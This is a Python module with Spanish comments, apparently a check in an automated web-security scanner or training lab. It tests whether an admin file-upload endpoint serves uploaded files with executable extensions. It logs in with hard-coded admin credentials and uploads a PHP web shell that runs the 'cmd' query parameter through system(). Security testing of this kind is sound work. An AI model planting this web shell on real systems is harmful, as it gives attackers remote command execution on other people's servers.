"""File Upload RCE: prueba evasiones de extension y confirma que el
archivo queda servido con una extension EJECUTABLE.

El archivo puede servirse por /static/uploads/<f> (Flask static) o por
/download/<f> (endpoint del CMS/Kirby). Se prueban ambos y se confirma
con sha256 que es exactamente el binario que subimos (descarta shells
viejas de runs anteriores).

Sobre el criterio: recuperar el archivo NO basta. Devolver lo que se
subio es el comportamiento normal y correcto de cualquier gestor de
archivos, asi que exigir solo eso marcaba como vulnerable a un objetivo
bien parcheado. Lo que convierte la subida en ejecucion remota es que la
RUTA SERVIDA conserve una extension que el servidor interprete: el fix
renombra `shell.php.jpg` a `<uuid>.jpg`, y un .jpg con bytes PHP dentro
no ejecuta nada. Por eso se mira la extension final de la URL servida."""
import hashlib
import io
import re
import time
from urllib.parse import urlparse

KEY = "rce"
SHARED_SESSION = True   # requiere login admin

_LINK_RX = re.compile(
    r"(?:/static/uploads/|/download/)[^\s\"'<>]+", re.IGNORECASE)

# Extensiones que un servidor puede llegar a interpretar. Si la ruta
# servida termina en una de estas, la subida es ejecucion potencial; si
# quedo como .jpg/.png, el contenido es inerte por mucho PHP que lleve.
_EXECUTABLE_EXT = {
    "php", "php3", "php4", "php5", "php7", "phtml", "phar",
    "asp", "aspx", "jsp", "jspx", "cgi", "pl", "py", "sh", "exe", "htaccess",
}


def _served_extension(served_url: str) -> str:
    name = urlparse(served_url).path.rsplit("/", 1)[-1].lower()
    return name.rsplit(".", 1)[-1] if "." in name else ""


def _find_links(text: str):
    return _LINK_RX.findall(text or "")


def _try_upload(attacker, url, fname, payload_bytes, sha):
    files = {"file": (fname, io.BytesIO(payload_bytes), "application/x-php")}
    r = attacker._post(url, files=files)
    if r is None or r.status_code not in (200, 302):
        return None

    links = _find_links(r.text)
    # El POST suele redirigir a /admin/files: buscar ahi tambien.
    for extra in (f"{attacker.base_url}/admin/files",
                  f"{attacker.base_url}/admin/upload",
                  f"{attacker.base_url}/admin"):
        page = attacker._get(extra)
        if page is not None:
            links += _find_links(page.text)

    seen = set()
    for hint in links:
        if hint in seen:
            continue
        seen.add(hint)
        test = hint if hint.startswith("http") else f"{attacker.base_url}{hint}"
        v = attacker._get(test)
        if v is not None and v.status_code == 200:
            if hashlib.sha256(v.content).hexdigest()[:16] == sha:
                return test
    return None


def run(attacker):
    attacker._start_clock()
    if not attacker._login_as("admin", "admin123"):
        return attacker._fail(KEY, f"{attacker.base_url}/admin/upload",
                              payload="shell.php",
                              description="No se pudo autenticar como admin.")

    url = f"{attacker.base_url}/admin/upload"
    base = f"CYBERSEC-{int(time.time()*1000)}"
    fnames = attacker.payloads(KEY) or ["shell.php"]

    neutralizado = None
    for i, fname in enumerate(fnames):
        marker = f"{base}-{i}"
        shell = (
            "<?php /* " + marker + " */ "
            "if(isset($_GET['cmd'])){ echo '<pre>';"
            " system($_GET['cmd']); echo '</pre>'; } ?>"
        ).encode()
        sha = hashlib.sha256(shell).hexdigest()[:16]
        served = _try_upload(attacker, url, fname, shell, sha)
        if not served:
            continue
        ext = _served_extension(served)
        if ext not in _EXECUTABLE_EXT:
            # Se guardo, pero renombrado a una extension inerte: el fix
            # hizo su trabajo. No es un hallazgo.
            neutralizado = (fname, ext)
            continue
        return attacker._ok(
            KEY, url,
            payload=f"{fname} (sha256={sha})",
            snippet=f"Shell subida y servida como .{ext}: {served}",
            description="Sin whitelist de extension; el archivo queda "
                        "servido con una extension ejecutable.",
            evidence={"served_url": served, "marker": marker,
                      "filename": fname, "extension_servida": ext,
                      "verified_byte_for_byte": True},
        )

    detail = "Ninguna variante quedo servida con extension ejecutable."
    if neutralizado:
        detail += (f" La ultima subida ({neutralizado[0]}) se almaceno "
                   f"renombrada como .{neutralizado[1]}, inerte.")
    return attacker._fail(KEY, url, payload=fnames[0], description=detail)
